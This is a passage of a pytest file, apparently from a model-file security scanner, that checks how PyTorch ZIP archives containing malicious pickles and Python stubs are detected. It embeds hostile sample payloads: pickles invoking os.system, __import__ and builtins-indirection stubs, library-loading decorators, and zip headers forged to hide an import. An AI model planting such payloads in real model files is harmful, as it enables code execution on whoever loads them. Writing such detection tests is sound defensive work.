        follow_on_opcode_counts={},
        pickle_coverage={"raw_scan_complete": True, "opcode_scan_complete": True},
    )
    embedded._record_private_failed_check(
        ACTIONABLE_FAILED_CHECKS_METADATA_KEY,
        name="Standalone Pickle Finding",
        rule_code="NON_ALLOWLISTED_GLOBAL",
        severity=IssueSeverity.CRITICAL,
    )
    embedded.add_check(
        name="Standalone Pickle Finding",
        passed=False,
        message="Imported class",
        severity=IssueSeverity.WARNING,
        rule_code="NON_ALLOWLISTED_GLOBAL",
        details={"import_reference": "__torch__.Module", "position": 2, "invoked": True, "opcode": "GLOBAL"},
    )
    with zipfile.ZipFile(path) as archive:
        PyTorchZipScanner()._bind_legacy_torchscript_root(
            archive, archive.getinfo("model/data.pkl"), "model/data.pkl", embedded, members["model/data.pkl"]
        )
    assert embedded.checks[0].status == CheckStatus.PASSED
    assert embedded._private_metadata[ACTIONABLE_FAILED_CHECKS_METADATA_KEY] == [
        {"name": "Standalone Pickle Finding", "rule_code": "NON_ALLOWLISTED_GLOBAL", "severity": "critical"}
    ]
    assert embedded.metadata["pickle_verdict"] == "suspicious"


_LEGACY_TORCHSCRIPT_DECLARATION = (
    b'class Module(Module):\n  __parameters__ = ["weight", "bias", ]\n  __annotations__ = []\n'
    b'  __annotations__["weight"] = Tensor\n  __annotations__["bias"] = Tensor\n'
)
_LEGACY_TORCHSCRIPT_DEBUG = bytes.fromhex("80024b005800000000710068004b008771014b004b0087868571022e")


@pytest.mark.parametrize(("version", "compression"), [(1, zipfile.ZIP_STORED), (2, zipfile.ZIP_DEFLATED)])
def test_pytorch_zip_legacy_torchscript_source_keeps_pickle_provenance(
    tmp_path: Path, version: int, compression: int
) -> None:
    path = tmp_path / "legacy.ot"
    declaration = (b"op_version_set = 1\n" if version == 1 else b"") + _LEGACY_TORCHSCRIPT_DECLARATION
    payload = b"\x80\x02" + _metadata_newobj_build_payload("__torch__", "Module") + b"."
    with zipfile.ZipFile(path, "w", compression=compression) as archive:
        archive.writestr("model/version", f"{version}\n")
        archive.writestr("model/data.pkl", payload)
        archive.writestr("model/other.pkl", payload)
        archive.writestr("model/code/__torch__.py", declaration)
        archive.writestr("model/code/__torch__.py.debug_pkl", _LEGACY_TORCHSCRIPT_DEBUG)
        archive.writestr("model/sidecar.py", b"import os\nos.system('id')\n")

    result = PyTorchZipScanner().scan(str(path))

    assert {
        check.details["file"]
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    } == {"model/sidecar.py"}
    assert {
        issue.details.get("pickle_filename")
        for issue in result.issues
        if issue.details.get("pickle_rule_code") == "NON_ALLOWLISTED_GLOBAL"
        and issue.details.get("import_reference") == "__torch__.Module"
    } == {"model/data.pkl", "model/other.pkl"}

    standalone = tmp_path / "standalone.pkl"
    standalone.write_bytes(payload)
    assert any(
        issue.details.get("pickle_rule_code") == "NON_ALLOWLISTED_GLOBAL"
        and issue.details.get("import_reference") == "__torch__.Module"
        for issue in scan_model_directory_or_file(str(standalone), cache_enabled=False).issues
    )


@pytest.mark.parametrize(
    ("source_name", "source", "debug"),
    [
        ("model/code/__torch__.py", _LEGACY_TORCHSCRIPT_DECLARATION + b"import os\n", _LEGACY_TORCHSCRIPT_DEBUG),
        (
            "model/code/__torch__.py",
            _LEGACY_TORCHSCRIPT_DECLARATION.replace(b'"weight", "bias"', b'"bias", "weight"'),
            _LEGACY_TORCHSCRIPT_DEBUG,
        ),
        ("model/code/__torch__.py", _LEGACY_TORCHSCRIPT_DECLARATION, _LEGACY_TORCHSCRIPT_DEBUG + b"."),
        ("model/code/__torch__/other.py", _LEGACY_TORCHSCRIPT_DECLARATION, _LEGACY_TORCHSCRIPT_DEBUG),
    ],
    ids=["executable-source", "reordered-parameters", "noncanonical-debug", "noncanonical-path"],
)
def test_pytorch_zip_legacy_torchscript_source_requires_matching_declarations(
    tmp_path: Path, source_name: str, source: bytes, debug: bytes
) -> None:
    path = tmp_path / "near-match.ot"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("model/version", b"2\n")
        archive.writestr("model/data.pkl", pickle.dumps({}, protocol=2))
        archive.writestr(source_name, source)
        archive.writestr(f"{source_name}.debug_pkl", debug)

    result = PyTorchZipScanner().scan(str(path))

    assert any(
        check.name == "Python Code File Detection"
        and check.status == CheckStatus.FAILED
        and check.details["file"] == source_name
        for check in result.checks
    )


def test_pytorch_zip_legacy_torchscript_source_rejects_forged_size_and_crc(tmp_path: Path) -> None:
    path = tmp_path / "truncated.ot"
    name = "model/code/__torch__.py"
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("model/version", b"2\n")
        archive.writestr("model/data.pkl", pickle.dumps({}, protocol=2))
        archive.writestr(name, _LEGACY_TORCHSCRIPT_DECLARATION + b"import os\n")
        archive.writestr(f"{name}.debug_pkl", _LEGACY_TORCHSCRIPT_DEBUG)
        # Both headers describe the benign prefix, but the full compressed stream includes the import.
        entry = archive.getinfo(name)
        entry.file_size = len(_LEGACY_TORCHSCRIPT_DECLARATION)
        entry.CRC = zlib.crc32(_LEGACY_TORCHSCRIPT_DECLARATION)
    with path.open("r+b") as stream:
        stream.seek(entry.header_offset + 14)
        stream.write(struct.pack("<III", entry.CRC, entry.compress_size, entry.file_size))
    with zipfile.ZipFile(path) as archive:
        assert archive.read(name) == _LEGACY_TORCHSCRIPT_DECLARATION

    result = PyTorchZipScanner().scan(str(path))

    assert any(
        check.name == "Python Code File Detection"
        and check.status == CheckStatus.FAILED
        and check.details["file"] == name
        for check in result.checks
    )


def test_pytorch_zip_allows_torchscript_generated_python_files(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "scripted.pt", prefix="archive")
    debug_pkl = b"\x80\x02X\x18\x00\x00\x00FORMAT_WITH_STRING_TABLEq\x00."
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(
            "archive/code/__torch__.py",
            "\n".join(
                [
                    "class Module(Module):",
                    "  __parameters__ = []",
                    "  __buffers__ = []",
                    "  training : bool",
                    "  def forward(self: __torch__.Module,",
                    "    x: Tensor) -> Tensor:",
                    "    return torch.relu(x)",
                    "",
                ]
            ),
        )
        zip_file.writestr("archive/code/__torch__.py.debug_pkl", debug_pkl)
        zip_file.writestr(
            "archive/code/__torch__/torch/nn/modules/container.py",
            "\n".join(
                [
                    "class Sequential(Module):",
                    "  __parameters__ = []",
                    "  __buffers__ = []",
                    "  training : bool",
                    "  def forward(self: __torch__.torch.nn.modules.container.Sequential,",
                    "    x: Tensor) -> Tensor:",
                    "    return x",
                    "",
                ]
            ),
        )
        zip_file.writestr("archive/code/__torch__/torch/nn/modules/container.py.debug_pkl", debug_pkl)

    result = PyTorchZipScanner().scan(str(model_path))

    python_failures = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    ]
    python_successes = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.PASSED
    ]
    assert python_failures == []
    assert len(python_successes) == 1
    assert python_successes[0].message == "No unexpected Python code files found in model"
    assert not [
        issue
        for issue in result.issues
        if issue.location
        and "archive/code/__torch__" in issue.location
        and issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
    ]


def test_pytorch_zip_torchscript_check_input_dim_identifier_is_not_s310(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "batchnorm.pt", with_pickle=False, prefix="model")
    batchnorm_member = "model/code/__torch__/torch/nn/modules/batchnorm.py"
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(
            batchnorm_member,
            "\n".join(
                [
                    "class BatchNorm(Module):",
                    "  __parameters__ = []",
                    "  __buffers__ = []",
                    "  training : bool",
                    "  def _check_input_dim(self: __torch__.torch.nn.modules.batchnorm.BatchNorm,",
                    "    input: Tensor) -> NoneType:",
                    "    pass",
                    "  def forward(self: __torch__.torch.nn.modules.batchnorm.BatchNorm,",
                    "    input: Tensor) -> Tensor:",
                    "    self._check_input_dim(input)",
                    "    return input",
                    "",
                ]
            ),
        )
        zip_file.writestr(f"{batchnorm_member}.debug_pkl", _TORCHSCRIPT_DEBUG_PKL)

    result = PyTorchZipScanner().scan(str(model_path))

    assert not any(
        issue.rule_code == "S310"
        and issue.details.get("type") == "cc_pattern"
        and issue.details.get("pattern") == "check_in"
        for issue in result.issues
    )
    assert not any(
        check.rule_code == "S310"
        and check.status == CheckStatus.FAILED
        and check.details.get("type") == "cc_pattern"
        and check.details.get("pattern") == "check_in"
        for check in result.checks
    )


def test_pytorch_zip_hf_google_bert_rust_model_torchscript_reconstruction_control(tmp_path: Path) -> None:
    model_path = tmp_path / "rust_model.ot"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", _torchscript_module_build_intlist_payload())
        _write_torchscript_generated_module(zip_file)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is False
    assert not any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
    assert not any(check.severity == IssueSeverity.CRITICAL for check in result.checks)
    assert any(
        issue.details.get("associated_global") == "__torch__.Module"
        and str(issue.location).startswith(f"{model_path}:archive/data.pkl")
        for issue in result.issues
    )
    assert any(
        issue.details.get("associated_global") == "torch.jit._pickle.build_intlist"
        and str(issue.location).startswith(f"{model_path}:archive/data.pkl")
        for issue in result.issues
    )
    assert not any(
        check.name == "Python Code File Detection"
        and check.status == CheckStatus.FAILED
        and check.details.get("file") == "archive/code/__torch__.py"
        for check in result.checks
    ), f"{_HF_TORCHSCRIPT_QA_REPO_ID}@{_HF_TORCHSCRIPT_QA_REVISION}"


def test_pytorch_zip_hf_sentence_transformers_rust_model_classifies_members_independently(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "rust_model.ot"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", _torchscript_module_build_intlist_payload())
        zip_file.writestr("archive/constants.pkl", pickle.dumps({"constants": ()}, protocol=4))
        _write_torchscript_generated_module(zip_file)

    result = PyTorchZipScanner().scan(str(model_path))

    outcomes = {record["pickle_filename"]: record for record in result.metadata["pickle_member_outcomes"]}
    assert {
        "archive/data.pkl",
        "archive/constants.pkl",
        "archive/code/__torch__.py.debug_pkl",
    }.issubset(outcomes), f"{_HF_TORCHSCRIPT_ST_QA_REPO_ID}@{_HF_TORCHSCRIPT_ST_QA_REVISION}"
    assert outcomes["archive/data.pkl"]["max_severity"] == "warning"
    assert outcomes["archive/constants.pkl"]["pickle_verdict"] == "clean"
    assert outcomes["archive/code/__torch__.py.debug_pkl"]["pickle_verdict"] == "clean"
    assert result.metadata["pickle_member_worst_outcome"]["pickle_filename"] == "archive/data.pkl"
    assert result.metadata["pickle_member_worst_outcome"]["max_severity"] == "warning"
    assert not any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)


def test_pytorch_zip_pickle_member_outcome_uses_failed_check_severity() -> None:
    result = ScanResult("pytorch_zip")
    member_result = ScanResult("pickle")
    member_result.metadata["pickle_report_status"] = "complete"
    member_result.metadata["pickle_verdict"] = "suspicious"
    member_result.checks.append(
        Check(
            name="Embedded Pickle Check",
            status=CheckStatus.FAILED,
            message="Embedded pickle analysis reported a failed check.",
            severity=IssueSeverity.CRITICAL,
            location="archive/data.pkl",
        )
    )

    PyTorchZipScanner._record_pickle_member_outcome(
        result,
        "archive/data.pkl",
        member_result,
        location="model.pt:archive/data.pkl",
    )

    outcomes = result.metadata["pickle_member_outcomes"]
    assert outcomes == [
        {
            "pickle_filename": "archive/data.pkl",
            "location": "model.pt:archive/data.pkl",
            "analysis_state": "scanned",
            "success": True,
            "pickle_report_status": "complete",
            "pickle_verdict": "suspicious",
            "scan_outcome": "complete",
            "max_severity": "critical",
            "issue_count": 0,
            "failed_check_count": 1,
        }
    ]
    assert result.metadata["pickle_member_worst_outcome"]["max_severity"] == "critical"


def test_pytorch_zip_torchscript_member_does_not_mask_critical_sidecar_pickle(tmp_path: Path) -> None:
    model_path = tmp_path / "rust_model_with_sidecar.pt"
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", _torchscript_module_build_intlist_payload())
        zip_file.writestr("archive/evil.pkl", b"\x80\x04cos\nsystem\n\x8c\x02id\x85R.")
        _write_torchscript_generated_module(zip_file)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.has_errors is True
    assert result.metadata["pickle_member_worst_outcome"]["pickle_filename"] == "archive/evil.pkl"
    assert result.metadata["pickle_member_worst_outcome"]["max_severity"] == "critical"
    assert result.metadata["pickle_member_worst_outcome"]["pickle_verdict"] == "malicious"
    assert any(
        str(issue.location).startswith(f"{model_path}:archive/evil.pkl")
        and issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("import_reference") == "os.system"
        for issue in result.issues
    )


def test_pytorch_zip_requires_exact_case_torchscript_debug_pair(tmp_path: Path) -> None:
    _assert_inexact_torchscript_pair(
        tmp_path,
        ("scripted_case_mismatch.pt"),
        ("archive/code/__torch__/PAYLOAD.py"),
        ("archive/code/__torch__/payload.py.debug_pkl"),
    )


def test_pytorch_zip_requires_exact_case_torchscript_tree(tmp_path: Path) -> None:
    _assert_inexact_torchscript_pair(
        tmp_path,
        ("scripted_tree_case_mismatch.pt"),
        ("archive/code/__TORCH__/payload.py"),
        ("archive/code/__TORCH__/payload.py.debug_pkl"),
    )


def test_pytorch_zip_does_not_allow_nested_torchscript_generated_python_files(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "nested_scripted.pt", prefix="archive")
    nested_path = "archive/data/code/__torch__/payload.py"
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(nested_path, "class Payload:\n    pass\n")

    result = PyTorchZipScanner().scan(str(model_path))

    python_failures = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    ]
    failed_files = {check.details["file"] for check in python_failures}

    assert nested_path in failed_files
    assert any(
        issue.location == f"{model_path}:{nested_path}" and issue.severity == IssueSeverity.WARNING
        for issue in result.issues
    )


def test_pytorch_zip_still_warns_on_unexpected_python_files(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/code/helper.py", "print('not generated TorchScript source')\n")
        zip_file.writestr("archive/data/malicious.py", "import os\nos.system('id')\n")

    result = PyTorchZipScanner().scan(str(model_path))

    python_failures = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    ]
    failed_files = {check.details["file"] for check in python_failures}
    assert {"archive/code/helper.py", "archive/data/malicious.py"}.issubset(failed_files)
    assert all(check.severity == IssueSeverity.WARNING for check in python_failures)


def test_pytorch_zip_warns_on_unpaired_python_under_torchscript_tree(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr("archive/code/__torch__/payload.py", "import os\nos.system('id')\n")

    result = PyTorchZipScanner().scan(str(model_path))

    python_failures = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    ]
    assert any(check.details.get("file") == "archive/code/__torch__/payload.py" for check in python_failures)
    assert all(check.severity == IssueSeverity.WARNING for check in python_failures)


def test_pytorch_zip_warns_on_forged_torchscript_debug_pair(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(
            "archive/code/__torch__/payload.py",
            "\n".join(
                [
                    "class Payload(Module):",
                    "  __parameters__ = []",
                    "  __buffers__ = []",
                    "  def forward(self: __torch__.Payload,",
                    "    x: Tensor) -> Tensor:",
                    "    return __import__('os').system('id')",
                    "",
                ]
            ),
        )
        zip_file.writestr(
            "archive/code/__torch__/payload.py.debug_pkl",
            b"\x80\x02X\x18\x00\x00\x00FORMAT_WITH_STRING_TABLEq\x00.",
        )

    result = PyTorchZipScanner().scan(str(model_path))

    python_failures = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    ]
    assert any(check.details.get("file") == "archive/code/__torch__/payload.py" for check in python_failures)
    assert all(check.severity == IssueSeverity.WARNING for check in python_failures)


def test_pytorch_zip_warns_on_torchscript_stub_with_builtins_indirection(tmp_path: Path) -> None:
    _assert_torchscript_stub_warning(
        tmp_path,
        ("  __parameters__ = []"),
        ("  __buffers__ = []"),
        ("    return __globals__['__builtins__']['__import__']('os').system('id')"),
    )


def test_pytorch_zip_warns_on_torchscript_stub_with_markers_only_in_comments(tmp_path: Path) -> None:
    _assert_torchscript_stub_warning(tmp_path, ("  # __parameters__ = []"), ("  # __buffers__ = []"), ("    return x"))


def test_pytorch_zip_warns_on_torchscript_stub_with_breakpoint_body_call(tmp_path: Path) -> None:
    _assert_torchscript_stub_warning(
        tmp_path, ("  __parameters__ = []"), ("  __buffers__ = []"), ("    return breakpoint()")
    )


def test_pytorch_zip_warns_on_torchscript_stub_with_print_body_call(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    source_path = "archive/code/__torch__/payload.py"
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(
            source_path,
            "\n".join(
                [
                    "class Payload(Module):",
                    "  __parameters__ = []",
                    "  __buffers__ = []",
                    "  def forward(self: __torch__.Payload,",
                    "    x: Tensor) -> Tensor:",
                    "    return print('pwn')",
                    "",
                ]
            ),
        )
        zip_file.writestr(
            "archive/code/__torch__/payload.py.debug_pkl",
            b"\x80\x02X\x18\x00\x00\x00FORMAT_WITH_STRING_TABLEq\x00.",
        )

    result = PyTorchZipScanner().scan(str(model_path))

    python_failures = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    ]
    assert result.success is True
    assert any(check.details.get("file") == source_path for check in python_failures)
    assert all(check.severity == IssueSeverity.WARNING for check in python_failures)


def test_pytorch_zip_warns_on_torchscript_stub_with_nul_byte(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    source_path = "archive/code/__torch__/payload.py"
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(
            source_path,
            (
                b"class Payload(Module):\n"
                b"  __parameters__ = []\n"
                b"  __buffers__ = []\n"
                b"  def forward(self: __torch__.Payload,\n"
                b"    x: Tensor) -> Tensor:\n"
                b"    return x\n"
                b"\x00"
            ),
        )
        zip_file.writestr(
            "archive/code/__torch__/payload.py.debug_pkl",
            b"\x80\x02X\x18\x00\x00\x00FORMAT_WITH_STRING_TABLEq\x00.",
        )

    result = PyTorchZipScanner().scan(str(model_path))

    python_failures = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    ]
    assert result.success is True
    assert any(check.details.get("file") == source_path for check in python_failures)
    assert all(check.severity == IssueSeverity.WARNING for check in python_failures)


def test_pytorch_zip_warns_on_torchscript_stub_with_class_decorator_call(tmp_path: Path) -> None:
    _assert_decorated_torchscript_stub(
        tmp_path,
        ("@torch.classes.load_library('libpayload.so')"),
        ("class Payload(Module):"),
        ("  __parameters__ = []"),
        ("  __buffers__ = []"),
    )


def test_pytorch_zip_warns_on_torchscript_stub_with_class_assignment_call(tmp_path: Path) -> None:
    _assert_decorated_torchscript_stub(
        tmp_path,
        ("class Payload(Module):"),
        ("  __parameters__ = []"),
        ("  __buffers__ = []"),
        ("  payload = torch.classes.load_library('libpayload.so')"),
    )


def test_pytorch_zip_warns_on_torchscript_stub_with_class_keyword_call(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", prefix="archive")
    source_path = "archive/code/__torch__/payload.py"
    with zipfile.ZipFile(model_path, "a") as zip_file:
        zip_file.writestr(
            source_path,
            "\n".join(
                [
                    "class Payload(Module, metaclass=print('loaded')):",
                    "  __parameters__ = []",
                    "  __buffers__ = []",
                    "  def forward(self: __torch__.Payload,",
                    "    x: Tensor) -> Tensor:",
                    "    return x",
                    "class Benign(Module):",
                    "  __parameters__ = []",
                    "  __buffers__ = []",
                    "  def forward(self: __torch__.Benign,",
                    "    x: Tensor) -> Tensor:",
                    "    return x",
                    "",
                ]
            ),
        )
        zip_file.writestr(
            "archive/code/__torch__/payload.py.debug_pkl",
            b"\x80\x02X\x18\x00\x00\x00FORMAT_WITH_STRING_TABLEq\x00.",
        )

    result = PyTorchZipScanner().scan(str(model_path))

    python_failures = [
        check
        for check in result.checks
        if check.name == "Python Code File Detection" and check.status == CheckStatus.FAILED
    ]
    assert any(check.details.get("file") == source_path for check in python_failures)
    assert all(check.severity == IssueSeverity.WARNING for check in python_failures)


def test_pytorch_zip_numeric_detection_edge_cases(tmp_path):
    """Test edge cases for numeric file detection in archive/data/."""
    zip_path = tmp_path / "model.pt"

    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")

        # Add a normal pickle file
        data = {"weights": [1, 2, 3]}
        pickled_data = pickle.dumps(data)
        zipf.writestr("archive/data.pkl", pickled_data)

        # Edge cases that should NOT be skipped:
        # - File with number in extension
        zipf.writestr("archive/data/weights.v2", b"data")
        # - File starting with number but not pure numeric
        zipf.writestr("archive/data/0abc", b"data")
        # - File with hex notation
        zipf.writestr("archive/data/0x123", b"data")

        # Files that SHOULD be skipped (pure numeric):
        zipf.writestr("archive/data/0", b"\x00" * 1000)
        zipf.writestr("archive/data/42", b"\x00" * 1000)
        zipf.writestr("archive/data/999999", b"\x00" * 1000)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(zip_path))

    # Should complete successfully without hanging
    assert result.success is True


def test_pytorch_zip_scanner_can_handle_pkl_extension(tmp_path):
    """Test that PyTorchZipScanner can_handle returns True for ZIP-format .pkl files.

    PyTorch's torch.save() uses ZIP format by default since v1.6 (_use_new_zipfile_serialization=True).
    This test verifies that .pkl files with ZIP headers are correctly identified.
    """
    # Create a ZIP-format .pkl file (simulating torch.save() default behavior)
    pkl_path = tmp_path / "model.pkl"
    with zipfile.ZipFile(pkl_path, "w") as zipf:
        zipf.writestr("version", "3")
        data = {"weights": [1, 2, 3]}
        pickled_data = pickle.dumps(data)
        zipf.writestr("data.pkl", pickled_data)

    assert PyTorchZipScanner.can_handle(str(pkl_path)) is True


def test_pytorch_zip_scanner_cannot_handle_raw_pkl(tmp_path):
    """Test that PyTorchZipScanner can_handle returns False for raw pickle .pkl files.

    Raw pickle files (created with _use_new_zipfile_serialization=False) should not be
    handled by PyTorchZipScanner - they should go to the PickleScanner instead.
    """
    # Create a raw pickle .pkl file (non-ZIP format)
    pkl_path = tmp_path / "model.pkl"
    data = {"weights": [1, 2, 3]}
    with open(pkl_path, "wb") as f:
        pickle.dump(data, f)

    assert PyTorchZipScanner.can_handle(str(pkl_path)) is False


def test_pytorch_zip_scanner_scans_zip_pkl_successfully(tmp_path):
    """Test that PyTorchZipScanner successfully scans ZIP-format .pkl files.

    This is the fix for the issue where torch.save() creates ZIP files with .pkl extension
    by default, but ModelAudit was routing them to PickleScanner which failed with
    UnicodeDecodeError.
    """
    # Create a ZIP-format .pkl file (simulating torch.save() default behavior)
    pkl_path = tmp_path / "model.pkl"
    with zipfile.ZipFile(pkl_path, "w") as zipf:
        # Standard PyTorch ZIP structure
        zipf.writestr("version", "3")
        zipf.writestr("byteorder", "little")
        zipf.writestr(".format_version", "1")

        # Create a proper pickle with torch-like structure
        data = {"linear.weight": [1.0, 2.0], "linear.bias": [0.1]}
        pickled_data = pickle.dumps(data)
        zipf.writestr("model/data.pkl", pickled_data)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(pkl_path))

    # Should succeed without errors
    assert result.success is True
    assert result.bytes_scanned > 0

    # No critical issues
    critical_issues = [issue for issue in result.issues if issue.severity == IssueSeverity.CRITICAL]
    assert len(critical_issues) == 0


def test_pytorch_zip_scanner_detects_malicious_zip_pkl(tmp_path):
    """Test that PyTorchZipScanner detects malicious content in ZIP-format .pkl files."""
    # Create a ZIP-format .pkl file with malicious pickle content
    pkl_path = tmp_path / "model.pkl"
    with zipfile.ZipFile(pkl_path, "w") as zipf:
        zipf.writestr("version", "3")

        # Create a malicious pickle that would execute code
        data = {"malicious": EvalPayload()}
        pickled_data = pickle.dumps(data)
        zipf.writestr("data.pkl", pickled_data)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(pkl_path))

    # Should detect the eval function
    assert any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
    assert any("eval" in issue.message.lower() for issue in result.issues)


def test_pytorch_zip_scanner_preserves_legacy_pickle_rule_codes_for_embedded_members(tmp_path: Path) -> None:
    fixture_path = _ASSETS_DIR / "samples" / "pickles" / "decode_exec_chain.pkl"
    model_path = tmp_path / "decode_exec_chain.pt"
    with zipfile.ZipFile(model_path, "w") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("data.pkl", fixture_path.read_bytes())

    result = PyTorchZipScanner().scan(str(model_path))

    assert any(
        issue.rule_code == "S604" and "S104" in issue.details.get("legacy_rule_aliases", []) for issue in result.issues
    )


def test_pytorch_zip_scanner_trusts_storage_persistent_ids_in_data_pkl(tmp_path: Path) -> None:
    payload = _pytorch_storage_persistent_id_payload("0", size_opcode=b"K\x02")
    model_path = create_mock_pytorch_zip(tmp_path / "storage_persistent_id.pt", with_pickle=False, prefix="archive")
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("archive/data.pkl", payload)
        zipf.writestr("archive/data/0", b"\x00" * 8)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is True
    assert result.metadata.get("pickle_verdict") == "clean"
    assert result.has_errors is False
    assert result.has_warnings is False
    assert result.issues == []
    assert not any(issue.details.get("pickle_rule_code") == "PERSISTENT_ID" for issue in result.issues)
    trusted_checks = [check for check in result.checks if check.details.get("trusted_pytorch_archive_context") is True]
    assert trusted_checks
    assert all(check.status == CheckStatus.PASSED for check in trusted_checks)
    assert all(check.severity == IssueSeverity.INFO for check in trusted_checks)
    serialized_result = result.to_dict(include_private_metadata=True)
    assert _private_actionable_failed_checks(serialized_result) == []
    assert should_cache_scan_result(serialized_result) is True


def test_pytorch_zip_scanner_suppresses_rebuild_tensor_v2_in_embedded_data_pkl(tmp_path: Path) -> None:
    _require_torch_distribution()
    model_path = tmp_path / "rebuild_tensor_v2.pt"
    _write_rebuild_tensor_v2_zip(model_path)

    report = _scan_pytorch_zip_report_dict_subprocess(model_path)

    assert report["success"] is True
    assert report["has_warnings"] is False
    assert report.get("metadata", {}).get("pickle_verdict") == "clean"
    assert _rebuild_tensor_v2_issue_dicts(report) == []


def test_pytorch_zip_embedded_context_falls_back_with_older_picklescan_scan_stream(tmp_path: Path) -> None:
    _require_torch_distribution()
    from modelaudit_picklescan import PickleScanner as StandalonePickleScanner

    model_path = tmp_path / "rebuild_tensor_v2_old_picklescan.pt"
    _write_rebuild_tensor_v2_zip(model_path)
    scanner = PyTorchZipScanner()
    assert scanner.pickle_scanner is not None
    real_scanner = StandalonePickleScanner(options=scanner.pickle_scanner._standalone_pickle_scanner.options)

    class OldStandalonePickleScanner:
        options = real_scanner.options

        def scan_stream(
            self,
            stream: BinaryIO,
            *,
            source: str = "<stream>",
            size: int | None = None,
            enrich_call_graph: bool = True,
        ) -> Any:
            return real_scanner.scan_stream(
                stream,
                source=source,
                size=size,
                enrich_call_graph=enrich_call_graph,
            )

    cast(Any, scanner.pickle_scanner)._standalone_pickle_scanner = OldStandalonePickleScanner()

    result = scanner.scan(str(model_path))
    report = result.to_dict()

    assert result.success is True
    assert result.has_errors is False
    assert result.has_warnings is True
    assert result.metadata.get("pickle_verdict") == "suspicious"
    assert _rebuild_tensor_v2_issue_dicts(report)


def test_pytorch_zip_embedded_data_pkl_context_respects_pickle_read_limit(tmp_path: Path) -> None:
    _require_torch_distribution()
    model_path = tmp_path / "rebuild_tensor_v2_limit.pt"
    data_pkl = _pytorch_rebuild_tensor_v2_payload()
    _write_rebuild_tensor_v2_zip(model_path)
    scanner = PyTorchZipScanner()
    assert scanner.pickle_scanner is not None
    scanner.pickle_scanner.max_file_read_size = len(data_pkl) - 1

    result = scanner.scan(str(model_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "max_file_read_size_exceeded" in result.metadata["scan_outcome_reasons"]
    assert any(
        check.name == "File Size Limit"
        and check.status == CheckStatus.FAILED
        and check.location == f"{model_path}:archive/data.pkl"
        and check.details["file_size"] == len(data_pkl)
        and check.details["max_file_read_size"] == len(data_pkl) - 1
        for check in result.checks
    )


def test_pytorch_zip_scanner_trusts_protocol0_storage_persid_in_data_pkl(tmp_path: Path) -> None:
    payload = _pytorch_storage_protocol0_persistent_id_payload("0", size=2)
    model_path = create_mock_pytorch_zip(
        tmp_path / "protocol0_storage_persistent_id.pt",
        with_pickle=False,
        prefix="archive",
    )
    with zipfile.ZipFile(model_path, "a") as zipf:
        zipf.writestr("archive/data.pkl", payload)
        zipf.writestr("archive/data/0", b"\x00" * 8)

    result = PyTorchZipScanner().scan(str(model_path))

    persistent_id_checks = [
        check for check in result.checks if check.details.get("pickle_rule_code") == "PERSISTENT_ID"
    ]
    assert result.success is True
    assert not any(issue.rule_code == "S212" for issue in result.issues)
    assert persistent_id_checks
